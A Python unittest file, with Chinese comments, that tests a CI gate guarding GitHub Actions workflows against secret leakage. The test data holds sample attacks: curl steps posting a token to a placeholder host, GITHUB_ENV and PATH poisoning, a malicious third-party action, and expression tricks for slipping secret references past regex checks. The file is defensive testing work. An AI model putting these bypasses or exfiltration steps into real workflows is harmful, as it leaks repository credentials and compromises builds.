"""check_workflow_secrets 白名单门禁自测：旧正则七路绕过逐一变异。

Run: python3 -m unittest tools.test_check_workflow_secrets
"""
import copy
import unittest

import yaml

from tools.check_workflow_secrets import check_doc

BASE = yaml.safe_load("""
name: Build
on:
  push: {branches: [main]}
  workflow_dispatch:
    inputs:
      enable_argo: {type: boolean, default: true}
      argo_domain: {type: string}
permissions: {contents: read}
jobs:
  gate:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262
        with: {persist-credentials: false}
  release:
    if: github.event_name == 'push'
    permissions: {contents: write}
    runs-on: ubuntu-22.04
    steps:
      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262
        with: {persist-credentials: false}
      - env: {EDGE_TOKEN: "${{ secrets.EDGE_TOKEN }}"}
        run: echo publish
""")


def mutated(fn):
    doc = copy.deepcopy(BASE)
    fn(doc)
    return check_doc("main.yml", doc)


class WorkflowSecretsTest(unittest.TestCase):
    def test_base_passes(self):
        self.assertEqual(check_doc("main.yml", copy.deepcopy(BASE)), [])

    def test_synonym_input_name(self):
        # 旧门禁只查 token/secret 等词：tg_key/relay_dsn 直接绕过。
        fails = mutated(lambda d: d[True]["workflow_dispatch"]["inputs"]
                        .update({"tg_key": {"type": "string"}}))
        self.assertTrue(any("tg_key" in f for f in fails), fails)

    def test_quoted_and_flow_style_input(self):
        doc = yaml.safe_load("""
on: {workflow_dispatch: {inputs: {"relay_credential": {type: string}}}}
permissions: {contents: read}
jobs: {gate: {runs-on: ubuntu-24.04, steps: [{run: "true"}]}}
""")
        self.assertTrue(check_doc("launcher.yml", doc))

    def test_input_type_change(self):
        fails = mutated(lambda d: d[True]["workflow_dispatch"]["inputs"]
                        .update({"enable_argo": {"type": "string"}}))
        self.assertTrue(fails)

    def test_credential_shaped_default(self):
        fails = mutated(lambda d: d[True]["workflow_dispatch"]["inputs"]
                        .update({"argo_domain": {
                            "type": "string",
                            "default": "ghp_" + "A" * 36}}))
        self.assertTrue(fails)

    def test_write_all_and_other_job_write(self):
        self.assertTrue(mutated(
            lambda d: d["jobs"]["gate"].update(
                {"permissions": "write-all"})))
        self.assertTrue(mutated(
            lambda d: d["jobs"]["gate"].update(
                {"permissions": {"contents": "write"}})))
        self.assertTrue(mutated(
            lambda d: d.update({"permissions": {"contents": "write"}})))

    def test_secrets_inherit_and_reusable(self):
        self.assertTrue(mutated(
            lambda d: d["jobs"].update(
                {"call": {"uses": "./.github/workflows/x.yml",
                          "secrets": "inherit"}})))

    def test_secret_in_wrong_job(self):
        self.assertTrue(mutated(
            lambda d: d["jobs"]["gate"]["steps"].append(
                {"env": {"T": "${{ secrets.EDGE_TOKEN }}"}, "run": "x"})))
        self.assertTrue(mutated(
            lambda d: d["jobs"]["release"]["steps"].append(
                {"env": {"T": "${{ secrets.OTHER_SECRET }}"}, "run": "x"})))

    def test_release_without_push_gate(self):
        self.assertTrue(mutated(
            lambda d: d["jobs"]["release"].pop("if")))

    def test_checkout_persist_credentials(self):
        self.assertTrue(mutated(
            lambda d: d["jobs"]["gate"]["steps"][0].pop("with")))
        self.assertTrue(mutated(
            lambda d: d["jobs"]["gate"]["steps"][0].update(
                {"with": {"persist-credentials": True}})))

    def _with_step_env(self, env, job_env=None):
        def fn(d):
            if job_env is not None:
                d["jobs"]["gate"]["env"] = job_env
            d["jobs"]["gate"]["steps"].append(
                {"name": "selftest", "env": env, "run": "true"})
        return mutated(fn)

    def test_notify_half_pair_rejected(self):
        # CI修复4：selftest 只给令牌 -> 半配停用、tg_ready=false 假红。
        fails = self._with_step_env(
            {"TG_BOT_TOKEN": "fake", "TG_API_BASE": "http://127.0.0.1:9"})
        self.assertTrue(any("半配" in f and "只填令牌" in f
                            for f in fails), fails)
        fails = self._with_step_env({"NOTIFY_CHAT": "424242"})
        self.assertTrue(any("半配" in f and "只填频道" in f
                            for f in fails), fails)
        # 一半填空串仍是半配（空=未填）。
        fails = self._with_step_env(
            {"TG_BOT_TOKEN": "fake", "TG_CHAT_ID": ""})
        self.assertTrue(any("半配" in f for f in fails), fails)

    def test_notify_paired_fake_loopback_passes(self):
        self.assertEqual(self._with_step_env({
            "TG_BOT_TOKEN": "fake", "TG_CHAT_ID": "424242",
            "TG_API_BASE": "http://127.0.0.1:18146"}), [])
        # 主名/别名混搭成对同样算数（core envAliases 口径）。
        self.assertEqual(self._with_step_env({
            "NOTIFY_TOKEN": "fake", "TG_CHAT_ID": "424242",
            "NOTIFY_API": "http://localhost:18145"}), [])
        # job 层三件套齐全：各 step 有效 env 都成对。
        self.assertEqual(self._with_step_env(
            {}, job_env={"TG_BOT_TOKEN": "fake",
                         "TG_CHAT_ID": "424242",
                         "TG_API_BASE": "http://127.0.0.1:18145"}), [])
        # job 层只给令牌、step 层补齐仍拒：其余 step 继承半配。
        fails = self._with_step_env(
            {"TG_CHAT_ID": "424242",
             "TG_API_BASE": "http://127.0.0.1:18145"},
            job_env={"TG_BOT_TOKEN": "fake"})
        self.assertTrue(any("半配" in f for f in fails), fails)
        # 两半都空/都不填：不启用通知，放行。
        self.assertEqual(self._with_step_env(
            {"TG_BOT_TOKEN": "", "TG_CHAT_ID": ""}), [])

    def test_notify_paired_without_loopback_rejected(self):
        for env in ({"TG_BOT_TOKEN": "fake", "TG_CHAT_ID": "424242"},
                    {"TG_BOT_TOKEN": "fake", "TG_CHAT_ID": "424242",
                     "TG_API_BASE": "https://api.telegram.org"}):
            fails = self._with_step_env(env)
            self.assertTrue(any("loopback" in f for f in fails), fails)

    def test_index_and_bare_context_bypasses(self):
        # 索引语法/toJSON 裸上下文/github.token/vars/动态索引：
        # 与点语法同判，裸与动态无条件拒。
        for expr in ("${{ secrets['EDGE_TOKEN'] }}",
                     '${{ secrets["EDGE_TOKEN"] }}',
                     "${{ toJSON(secrets) }}",
                     "${{ secrets[github.ref] }}",
                     "${{ secrets.* }}",
                     "${{ github.token }}",
                     "${{ github['token'] }}",
                     "${{ inputs['evil'] }}",
                     "${{ github.event.inputs['evil'] }}",
                     "${{ toJSON(inputs) }}",
                     "${{ vars.FOO }}"):
            fails = mutated(lambda d, e=expr: d["jobs"]["gate"]
                            ["steps"].append({"run": "echo " + e}))
            self.assertTrue(fails, expr)
        # release job 内 github.token 合法（等价 GITHUB_TOKEN）。
        self.assertEqual(mutated(lambda d: d["jobs"]["release"]
                                 ["steps"].append(
                                     {"env": {"GH_TOKEN":
                                              "${{ github.token }}"},
                                      "run": "x"})), [])
        # run 脚本里 Python secrets 模块不误伤。
        self.assertEqual(mutated(lambda d: d["jobs"]["gate"]
                                 ["steps"].append(
                                     {"run": "python3 -c "
                                      "'import secrets; "
                                      "print(secrets.token_hex(4))'"})), [])

    def test_spaced_and_case_variant_refs(self):
        # bug-hunt6 第14队：secrets . X / SECRETS.X 是真引用，
        # 旧正则全放行。gate job 内一律拒，release 内白名单名
        # 的大小写/空白变体仍合法（归一后判）。
        for expr in ("${{ secrets . EDGE_TOKEN }}",
                     "${{ SECRETS.EDGE_TOKEN }}",
                     "${{ Secrets . edge_token }}",
                     "${{ secrets['edge_token'] }}",
                     "${{ SECRETS [ 'EDGE_TOKEN' ] }}",
                     "${{ github . token }}",
                     "${{ GitHub['Token'] }}",
                     "${{ VARS . FOO }}",
                     "${{ vars . FOO }}",
                     "${{ inputs . evil }}",
                     "${{ github . event . inputs . EVIL }}",
                     "${{ SECRETS . * }}",
                     "${{ toJSON(SECRETS) }}"):
            fails = mutated(lambda d, e=expr: d["jobs"]["gate"]
                            ["steps"].append({"run": "echo " + e}))
            self.assertTrue(fails, expr)
        # release 内等价变体放行（不是把合法引用误杀）。
        for expr in ("${{ secrets . EDGE_TOKEN }}",
                     "${{ Secrets.edge_token }}",
                     "${{ github . token }}"):
            self.assertEqual(mutated(
                lambda d, e=expr: d["jobs"]["release"]["steps"]
                .append({"env": {"T": e}, "run": "x"})), [], expr)
        # 顶层变体同样拒。
        self.assertTrue(mutated(
            lambda d: d.update(
                {"run-name": "${{ SECRETS . EDGE_TOKEN }}"})))

    def test_release_if_must_match_exactly(self):
        for cond in ("github.event_name == 'push' || true",
                     "github.event_name == 'push' || "
                     "github.event_name == 'workflow_dispatch'",
                     "always() && github.event_name == 'push'",
                     "github.event_name != 'pull_request'"):
            fails = mutated(lambda d, c=cond: d["jobs"]["release"]
                            .update({"if": c}))
            self.assertTrue(fails, cond)
        # ${{ }} 包裹与双引号归一后等价，放行。
        self.assertEqual(mutated(lambda d: d["jobs"]["release"]
                                 .update({"if": '${{ github.event_name'
                                          ' == "push" }}'})), [])

    def test_trigger_and_action_allowlists(self):
        for trigger in ("workflow_run", "issue_comment", "schedule",
                        "release", "repository_dispatch"):
            fails = mutated(lambda d, t=trigger: d[True]
                            .update({t: None}))
            self.assertTrue(fails, trigger)
        # SHA 钉版的第三方 action 仍拒（白名单外）。
        fails = mutated(lambda d: d["jobs"]["gate"]["steps"].append(
            {"uses": "evil/backdoor@" + "a" * 40}))
        self.assertTrue(fails)
        fails = mutated(lambda d: d["jobs"]["gate"]["steps"].append(
            {"uses": "./.github/actions/local"}))
        self.assertTrue(fails)

    def test_top_level_refs_and_read_all(self):
        self.assertTrue(mutated(
            lambda d: d.update(
                {"run-name": "${{ secrets.EDGE_TOKEN }}"})))
        self.assertTrue(mutated(
            lambda d: d.update({"permissions": "read-all"})))
        self.assertTrue(mutated(
            lambda d: d["jobs"]["gate"].update(
                {"permissions": "read-all"})))
        self.assertTrue(mutated(
            lambda d: d["jobs"]["gate"].update(
                {"runs-on": "self-hosted"})))
        self.assertTrue(mutated(
            lambda d: d["jobs"]["gate"].update(
                {"environment": "prod"})))

    def test_workflow_enumeration(self):
        import os
        import tempfile
        from tools.check_workflow_secrets import workflow_files
        with tempfile.TemporaryDirectory() as tmp:
            directory = os.path.join(tmp, ".github", "workflows")
            os.makedirs(directory)
            for name in ("main.yml", "launcher.yml", "evil.yaml",
                         "notes.txt"):
                open(os.path.join(directory, name), "w").close()
            self.assertEqual(workflow_files(tmp),
                             ["evil.yaml", "launcher.yml", "main.yml"])

    def test_unpinned_action_and_pr_target(self):
        self.assertTrue(mutated(
            lambda d: d["jobs"]["gate"]["steps"].append(
                {"uses": "actions/checkout@v4"})))
        self.assertTrue(mutated(
            lambda d: d[True].update({"pull_request_target": None})))


if __name__ == "__main__":
    unittest.main()


class Hunt7SecretsTest(unittest.TestCase):
    """hunt7 第14队 P1 两族 + 拓扑钉变异。"""

    def test_expression_string_truncation_bypass(self):
        # }} 藏进字符串字面量：旧非贪婪正则截断后小写名/
        # 裸上下文/vars 全放行。
        for expr in ("${{ format('{0} }}', secrets.edge_token) }}",
                     "${{ format('{0} }}', toJSON(secrets)) }}",
                     "${{ format('{0} }}', vars.MY_SECRET) }}",
                     "${{ format('{0} }}', inputs.evil) }}",
                     "${{ format('it''s }}', secrets.edge_token) }}"):
            fails = mutated(lambda d, e=expr: d["jobs"]["gate"]
                            ["steps"].append({"run": "echo " + e}))
            self.assertTrue(fails, expr)
        # checkout with.token 同形态小写 secret。
        fails = mutated(lambda d: d["jobs"]["gate"]["steps"].append(
            {"uses": "actions/checkout@"
                     "11d5960a326750d5838078e36cf38b85af677262",
             "with": {"persist-credentials": False,
                      "token": "${{ format('{0} }}', "
                               "secrets.edge_token) }}"}}))
        self.assertTrue(fails)
        # release 内合法引用带字符串 }} 不误杀。
        self.assertEqual(mutated(
            lambda d: d["jobs"]["release"]["steps"].append(
                {"env": {"T": "${{ format('{0} }}', "
                              "secrets.EDGE_TOKEN) }}"},
                 "run": "x"})), [])

    def test_new_workflow_release_cannot_take_secrets(self):
        doc = copy.deepcopy(BASE)
        self.assertTrue(check_doc("evil.yml", doc))
        self.assertTrue(check_doc("evil.yaml", doc))
        # launcher.yml 里 publish job 同样不许（只许 release）。
        doc2 = copy.deepcopy(BASE)
        doc2["jobs"]["publish"] = doc2["jobs"].pop("release")
        self.assertTrue(check_doc("launcher.yml", doc2))
        self.assertEqual(check_doc("main.yml", doc2), [])

    def test_master_release_if_rejected(self):
        fails = mutated(lambda d: d["jobs"]["release"].update(
            {"if": "github.event_name == 'push' && "
                   "(github.ref == 'refs/heads/main' || "
                   "github.ref == 'refs/heads/master')"}))
        self.assertTrue(fails)

    def _real_docs(self):
        from tools.check_workflow_secrets import load_docs
        from tools.release_freshness import load_patterns
        docs = load_docs()
        patterns = {name: load_patterns(name) for name in docs}
        return docs, patterns

    def test_real_topology_passes(self):
        from tools.check_workflow_secrets import check_topology
        docs, patterns = self._real_docs()
        self.assertEqual(
            check_topology(docs, patterns_by_file=patterns), [])

    def test_topology_mutations_rejected(self):
        from tools.check_workflow_secrets import check_topology
        docs, patterns = self._real_docs()

        def check(mutator):
            mutated_docs = copy.deepcopy(docs)
            mutator(mutated_docs)
            return check_topology(
                mutated_docs, patterns_by_file=patterns)

        # 删 needs：发布闭包不再覆盖全部 job。
        def drop_needs(d):
            for job in d["main.yml"]["jobs"].values():
                if isinstance(job, dict) and "needs" in job:
                    job.pop("needs")
        self.assertTrue(check(drop_needs))
        # 删 fresh2 复查步。
        def drop_fresh2(d):
            for doc in d.values():
                for job in doc["jobs"].values():
                    if isinstance(job, dict):
                        job["steps"] = [
                            s for s in job.get("steps") or []
                            if not (isinstance(s, dict)
                                    and s.get("id") == "fresh2")]
        self.assertTrue(check(drop_fresh2))
        # 挪走秘密门调用（两 workflow 都删）。
        def drop_gate(d):
            for doc in d.values():
                for job in doc["jobs"].values():
                    if isinstance(job, dict):
                        for step in job.get("steps") or []:
                            if isinstance(step, dict) and \
                                    "check_workflow_secrets" in \
                                    (step.get("run") or ""):
                                step["run"] = step["run"].replace(
                                    "python3 tools/"
                                    "check_workflow_secrets.py",
                                    "true")
        self.assertTrue(check(drop_gate))
        # 加回 master 双分支。
        def add_master(d):
            d["main.yml"][True]["push"]["branches"] = \
                ["main", "master"]
        self.assertTrue(check(add_master))
        # 共用互斥组（pending 取消丢发布）。
        def share_group(d):
            for doc in d.values():
                for job in doc["jobs"].values():
                    if isinstance(job, dict) and \
                            isinstance(job.get("concurrency"), dict):
                        job["concurrency"]["group"] = \
                            "latest-release"
        self.assertTrue(check(share_group))
        # 路径表解析漂移（少一条 pattern）。
        drifted = {k: list(v) for k, v in patterns.items()}
        drifted["main.yml"] = drifted["main.yml"][1:]
        self.assertTrue(check_topology(
            copy.deepcopy(docs), patterns_by_file=drifted))


class Hunt8TopologyTest(unittest.TestCase):
    """hunt8 第14队：真实 workflow doc 变异必须判红。"""

    def _docs(self):
        from tools.check_workflow_secrets import load_docs
        return load_docs()

    def _topology(self, docs):
        from tools.check_workflow_secrets import check_topology
        patterns = {}
        for name in ("main.yml", "launcher.yml"):
            trig = docs[name].get("on", docs[name].get(True)) or {}
            patterns[name] = (trig.get("push") or {}).get("paths") or []
        return check_topology(docs, patterns_by_file=patterns)

    def _gate_step(self, docs):
        for step in docs["main.yml"]["jobs"]["gate"]["steps"]:
            if "check_workflow_secrets.py" in (step.get("run") or ""):
                return step
        raise AssertionError("gate step not found")

    def test_real_docs_pass_topology(self):
        self.assertEqual(self._topology(self._docs()), [])

    def test_gate_step_conditional_skip(self):
        docs = self._docs()
        self._gate_step(docs)["if"] = (
            "github.event_name == 'pull_request'")
        self.assertTrue(self._topology(docs))
        self.assertTrue(check_doc("main.yml", docs["main.yml"]) or
                        self._topology(docs))

    def test_gate_job_continue_on_error(self):
        docs = self._docs()
        docs["main.yml"]["jobs"]["gate"]["continue-on-error"] = True
        self.assertTrue(check_doc("main.yml", docs["main.yml"]))

    def test_shell_and_defaults_and_checkout_swap(self):
        docs = self._docs()
        self._gate_step(docs)["shell"] = "echo {0}"
        self.assertTrue(check_doc("main.yml", docs["main.yml"]))
        docs = self._docs()
        docs["main.yml"]["defaults"] = {"run": {"shell": "echo {0}"}}
        self.assertTrue(check_doc("main.yml", docs["main.yml"]))
        docs = self._docs()
        for step in docs["main.yml"]["jobs"]["gate"]["steps"]:
            if "checkout" in (step.get("uses") or ""):
                step["with"] = {"persist-credentials": False,
                                "repository": "attacker/repo",
                                "ref": "main", "path": "."}
        self.assertTrue(check_doc("main.yml", docs["main.yml"]))

    def _pub_steps(self, docs):
        jobs = docs["main.yml"]["jobs"]
        job = jobs.get("release") or jobs["publish"]
        return job["steps"]

    def test_publish_step_condition_exact(self):
        for cond in ("steps.fresh.outputs.fresh == 'true' || true",
                     "!(steps.fresh.outputs.fresh == 'true')",
                     "${{ steps.fresh.outputs.fresh == 'true' }}"
                     " || ${{ true }}"):
            docs = self._docs()
            for step in self._pub_steps(docs):
                run = step.get("run") or ""
                if "gh release upload" in run or \
                        "publish_heying.js" in run or \
                        "publish_pack.py" in run:
                    step["if"] = cond
                    break
            self.assertTrue(self._topology(docs), cond)

    def test_unmarked_publish_step(self):
        docs = self._docs()
        self._pub_steps(docs).append({
            "name": "sneaky",
            "env": {"GH_TOKEN": "${{ github.token }}"},
            "run": "gh api repos/x/y/releases -f tag_name=latest"})
        self.assertTrue(self._topology(docs))

    def test_fresh_step_env_unpinned(self):
        docs = self._docs()
        for step in self._pub_steps(docs):
            if step.get("id") == "fresh":
                step["env"] = {"GH_TOKEN": "${{ github.token }}",
                               "PYTHONPATH": "/tmp/stub"}
        self.assertTrue(self._topology(docs))
        self.assertTrue(check_doc("main.yml", docs["main.yml"]))

    def test_concurrency_reserved_group(self):
        evil = copy.deepcopy(BASE)
        evil["jobs"]["gate"]["concurrency"] = {
            "group": "LATEST-RELEASE-MAIN",
            "cancel-in-progress": True}
        self.assertTrue(check_doc("evil.yml", evil))
        evil2 = copy.deepcopy(BASE)
        evil2["concurrency"] = {
            "group": "build-push-refs/heads/main",
            "cancel-in-progress": True}
        self.assertTrue(check_doc("evil.yml", evil2))

    def test_vars_implicit_if(self):
        for cond in ("vars.MY_SECRET != ''",
                     "vars['MY_SECRET'] != ''",
                     "toJSON(vars) != ''"):
            fails = mutated(lambda d, c=cond: d["jobs"]["gate"]
                            ["steps"].append(
                                {"if": c, "run": "true"}))
            self.assertTrue(fails, cond)

    def test_uppercase_workflow_variant_and_dup_keys(self):
        import os
        import tempfile
        from tools.check_workflow_secrets import (
            check_yaml_structure, workflow_variant_files)
        with tempfile.TemporaryDirectory() as tmp:
            wf = os.path.join(tmp, ".github", "workflows")
            os.makedirs(wf)
            for name in ("ok.yml", "evil.YML", "evil.YAML"):
                with open(os.path.join(wf, name), "w") as fh:
                    fh.write("name: x\n")
            os.makedirs(os.path.join(tmp, ".github", "Workflows"))
            variants = workflow_variant_files(tmp)
            self.assertEqual(len(variants), 3, variants)
            with open(os.path.join(wf, "ok.yml"), "w") as fh:
                fh.write("name: x\njobs:\n  a:\n    runs-on: u\n"
                         "    runs-on: u\n")
            self.assertTrue(check_yaml_structure(tmp))


class Hunt9WorkflowTest(unittest.TestCase):
    """hunt9 第14队 P2-1/2/5/6/7/8 + P3。"""

    def _docs(self):
        from tools.check_workflow_secrets import load_docs
        return load_docs()

    def _topology(self, docs):
        from tools.check_workflow_secrets import check_topology
        patterns = {}
        for name in ("main.yml", "launcher.yml"):
            trig = docs[name].get("on", docs[name].get(True)) or {}
            patterns[name] = (trig.get("push") or {}).get(
                "paths") or []
        return check_topology(docs, patterns_by_file=patterns)

    def _pub_job(self, docs):
        jobs = docs["main.yml"]["jobs"]
        return jobs.get("release") or jobs["publish"]

    def test_credential_step_recognized_by_value(self):
        # env 改名 TOKEN + 无 fresh 条件 curl 步：拓扑判红。
        docs = self._docs()
        self._pub_job(docs)["steps"].insert(0, {
            "name": "sneaky",
            "env": {"TOKEN": "${{ secrets.EDGE_TOKEN }}"},
            "run": "curl -d \"$TOKEN\" https://example.invalid"})
        self.assertTrue(self._topology(docs))
        # job 级凭据 env：check_doc 判红。
        docs = self._docs()
        self._pub_job(docs)["env"] = {
            "EDGE_TOKEN": "${{ secrets.EDGE_TOKEN }}"}
        self.assertTrue(check_doc("main.yml", docs["main.yml"]))

    def test_secrets_step_run_pinned(self):
        docs = self._docs()
        steps = self._pub_job(docs)["steps"]
        # 合影有 secrets 步；小/大影无则插入伪造形验证钉死。
        secrets = [s for s in steps if s.get("id") == "secrets"]
        if secrets:
            secrets[0]["run"] = (
                "curl -d \"$EDGE_TOKEN\" https://example.invalid\n"
                "echo \"ready=true\" >> \"$GITHUB_OUTPUT\"")
        else:
            fresh_idx = next(
                i for i, s in enumerate(steps)
                if s.get("id") == "fresh")
            steps.insert(fresh_idx + 1, {
                "id": "secrets",
                "env": {
                    "EDGE_TOKEN": "${{ secrets.EDGE_TOKEN }}",
                    "MANIFEST_SIGNING_KEY":
                        "${{ secrets.MANIFEST_SIGNING_KEY }}"},
                "run": "curl -d \"$EDGE_TOKEN\" "
                       "https://example.invalid\n"
                       "echo \"ready=true\" >> "
                       "\"$GITHUB_OUTPUT\""})
        self.assertTrue(self._topology(docs))

    def test_github_env_path_poisoning(self):
        for run in ('echo "PYTHONPATH=$PWD/stub" >> "$GITHUB_ENV"',
                    'echo "$PWD/stubbin" >> "$GITHUB_PATH"'):
            fails = mutated(lambda d, r=run: d["jobs"]["gate"]
                            ["steps"].append({"run": r}))
            self.assertTrue(fails, run)

    def test_action_with_whitelist(self):
        sha = "a" * 40
        for step in (
                {"uses": "actions/cache@" + sha,
                 "with": {"path": "tools", "key": "x"}},
                {"uses": "actions/download-artifact@" + sha,
                 "with": {"name": "helpers", "path": "."}},
                {"uses": "actions/upload-artifact@" + sha,
                 "with": {"name": "helpers", "path": "tools"}},
                {"uses": "actions/setup-go@" + sha,
                 "with": {"go-version-file": "stub/go.mod",
                          "cache": True}}):
            fails = mutated(lambda d, s=step: d["jobs"]["gate"]
                            ["steps"].append(s))
            self.assertTrue(fails, step)

    def test_env_execution_family(self):
        for key in ("GOFLAGS", "GH_HOST", "CC",
                    "GIT_CONFIG_COUNT", "GOTOOLCHAIN",
                    "PYTHONWARNINGS"):
            fails = mutated(lambda d, k=key: d["jobs"]["gate"]
                            .update({"env": {k: "x"}}))
            self.assertTrue(fails, key)

    def test_docs_topology_pinned(self):
        docs = self._docs()
        self.assertEqual(self._topology(docs), [])
        docs = self._docs()
        docs["docs.yml"]["jobs"]["docs"]["steps"][1]["if"] = (
            "github.event_name == 'pull_request'")
        self.assertTrue(self._topology(docs))
        docs = self._docs()
        docs["docs.yml"]["jobs"]["docs"]["steps"][1]["run"] = "true"
        self.assertTrue(self._topology(docs))
        docs = self._docs()
        docs["docs.yml"][True]["push"]["paths"] = ["**.md"]
        self.assertTrue(self._topology(docs))

    def test_paths_negation_and_charclass(self):
        for pattern in ("!admin.go", "config[0-9].json",
                        "*.{go,mod}"):
            docs = self._docs()
            trig = docs["main.yml"].get(
                "on", docs["main.yml"].get(True))
            trig["push"]["paths"] = list(
                trig["push"]["paths"]) + [pattern]
            self.assertTrue(self._topology(docs), pattern)

    def test_untrusted_interpolation_and_dup_id_and_perms(self):
        fails = mutated(lambda d: d["jobs"]["gate"]["steps"]
                        .append({"run": 'echo "${{ github.event.'
                                        'pull_request.title }}"'}))
        self.assertTrue(fails)
        fails = mutated(lambda d: d["jobs"]["gate"]["steps"]
                        .extend([{"id": "x", "run": "true"},
                                 {"id": "x", "run": "true"}]))
        self.assertTrue(fails)
        fails = mutated(lambda d: d.pop("permissions"))
        self.assertTrue(fails)
